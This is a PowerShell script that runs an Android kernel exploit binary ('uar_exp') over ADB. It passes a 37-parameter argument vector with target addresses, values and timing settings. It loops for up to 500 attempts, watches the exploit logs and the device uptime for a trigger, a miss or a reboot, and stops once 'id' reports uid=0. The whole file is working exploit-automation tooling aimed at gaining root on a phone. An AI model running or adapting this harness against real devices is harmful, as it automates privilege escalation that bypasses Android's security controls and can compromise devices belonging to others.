param(
  [int]$Hot = 1000,
  [int]$Mode = 0,
  [int]$Payload = 4096,
  [string]$Target = '0x0',
  [string]$Value = '0',
  [int]$Users = 2,
  [string]$Destructor = '0x0',
  [int]$Attempts = 1,
  [int]$Base = 380000,
  [int]$Delay = 80,
  [int]$DelayStep = 0,
  [int]$SleepUs = 1000000,
  [int]$Diag = 0,
  [int]$SpyV = 0,
  [int]$SpyCpu = 1,
  [int]$SpyOoo = 0,
  [int]$ExtraV = 0,
  [int]$SpinHold = 0,
  [int]$Hop = 0,
  [int]$RpHot = 0,
  [int]$Sf = 0,
  [string]$Bin = 'uar_exp',
  [int]$TimeoutSec = 60,
  [int]$MaxRuns = 500,
  [switch]$WaitOnReboot,
  [string]$Tag = 'run'
)
$ErrorActionPreference = 'Continue'
$A = 'C:\Android\adb.exe'
$dev = 'REDACTED'
$baseTag = $Tag

function Test-IsRootUid0 {
  param([string]$IdOutput)
  return ($IdOutput -match '\buid=0\b')
}

$st = (& $A -s $dev get-state 2>&1 | Out-String)
if ($st -notmatch 'device') { Write-Host 'DEVICE_ABSENT'; exit 2 }

$initialId = (& $A -s $dev shell 'id' 2>&1 | Out-String).Trim()
if (Test-IsRootUid0 $initialId) {
  Write-Host "ALREADY_ROOT id=$initialId"
  exit 0
}

$gotRoot = $false
$curDelay = $Delay

for ($run = 1; $run -le $MaxRuns; $run++) {
  $iterTag = "${baseTag}_${run}"

  # 37-position argument vector (see uar_exp.c main()).
  $argv = @(
    $Attempts, $Base, $curDelay, 0, $Hot, $Mode, $Payload, $Diag, $SleepUs,
    $Target, $Value, $Users, 0, 0, 0, 0, $Sf, 0, 4, 2, 3,
    0, 0, 0, 0, 0, 0, 0, 0, $SpyV, $SpyCpu, $SpyOoo, $ExtraV, $Destructor, $SpinHold, $Hop, $RpHot
  )
  if ($argv.Count -ne 37) { throw "argv count $($argv.Count) != 37" }
  $argstr = ($argv | ForEach-Object { "$_" }) -join ' '

  $st = (& $A -s $dev get-state 2>&1 | Out-String)
  if ($st -notmatch 'device') {
    if ($WaitOnReboot) {
      Write-Host "RUN=$run DEVICE_OFFLINE -> waiting for ADB..."
      & $A -s $dev wait-for-device 2>&1 | Out-Null
      Start-Sleep -Seconds 2
      continue
    }
    Write-Host 'DEVICE_ABSENT'
    exit 2
  }

  $l0raw = (& $A -s $dev shell 'wc -l < /data/local/tmp/exp_stage.log' 2>&1 | Out-String).Trim()
  $l0 = 0
  [void][int]::TryParse($l0raw, [ref]$l0)
  $up0raw = (& $A -s $dev shell 'cat /proc/uptime' 2>&1 | Out-String)
  if ($up0raw -notmatch '^\s*([0-9.]+)') { Write-Host 'NO_UPTIME'; exit 3 }
  $u0 = [double]$Matches[1]
  $f0 = (& $A -s $dev shell 'cat /sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq' 2>&1 | Out-String).Trim()
  Write-Host ("LAUNCH iter={0}/{1} tag={2} hot={3} mode={4} target={5} value={6} users={7} dtor={8} attempts={9} delay={10} spin={11} l0={12} uptime0={13} freq0={14}" -f `
    $run, $MaxRuns, $iterTag, $Hot, $Mode, $Target, $Value, $Users, $Destructor, $Attempts, $curDelay, $SpinHold, $l0, $u0, $f0)

  $cmd = "cd /data/local/tmp; nohup ./$Bin $argstr >/data/local/tmp/exp_${iterTag}.log 2>&1 & echo PID=`$!"
  & $A -s $dev shell $cmd | Out-Null

  $outcome = 'TIMEOUT'
  $finalU = $u0
  $iters = [int]($TimeoutSec * 2)
  for ($i = 0; $i -lt $iters; $i++) {
    Start-Sleep -Milliseconds 500
    $poll = (& $A -s $dev shell "cat /proc/uptime; tail -n 40 /data/local/tmp/exp_${iterTag}.log 2>/dev/null" 2>&1 | Out-String)
    if ($poll -notmatch '^\s*([0-9.]+)') { $outcome = 'ADB_LOST'; break }
    $u = [double]$Matches[1]; $finalU = $u
    if ($u -lt ($u0 - 1)) { $outcome = 'REBOOT'; break }
    if ($poll -match 'SURVIVED') { $outcome = 'SURVIVED'; break }
    if ($poll -match 'TRIGGER returned') { $outcome = 'TRIGGERED'; continue }
    if ($poll -match 'GATE none') { $outcome = 'MISS'; break }
    if ($poll -match 'TRIGGER victim') { continue }
  }
  Write-Host ("OUTCOME iter={0} tag={1} result={2} uptime={3}" -f $run, $iterTag, $outcome, $finalU)

  if ($outcome -eq 'REBOOT' -or $outcome -eq 'ADB_LOST') {
    if ($WaitOnReboot) {
      Write-Host "Device rebooted/disconnected on iter $run; waiting for ADB recovery..."
      & $A -s $dev wait-for-device 2>&1 | Out-Null
      Start-Sleep -Seconds 3
      $curDelay += $DelayStep
      continue
    }
    break
  }

  Write-Host '--- new stage ---'
  & $A -s $dev shell "sed -n '$($l0+1),`$p' /data/local/tmp/exp_stage.log 2>/dev/null" 2>&1
  Write-Host '--- stdout tail ---'
  & $A -s $dev shell "tail -n 30 /data/local/tmp/exp_${iterTag}.log 2>/dev/null" 2>&1
  Write-Host '--- health ---'
  $healthOut = (& $A -s $dev shell 'cat /proc/uptime; id; getenforce; cat /proc/sys/kernel/perf_event_paranoid 2>/dev/null; cat /sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq' 2>&1 | Out-String)
  Write-Output $healthOut.TrimEnd()

  if (Test-IsRootUid0 $healthOut) {
    Write-Host "SUCCESS_UID_0 iter=$run tag=$iterTag"
    $gotRoot = $true
    break
  }

  $curDelay += $DelayStep
}

if (-not $gotRoot) {
  Write-Host "STOPPED_WITHOUT_UID_0 completed_runs=$run"
  exit 1
}

exit 0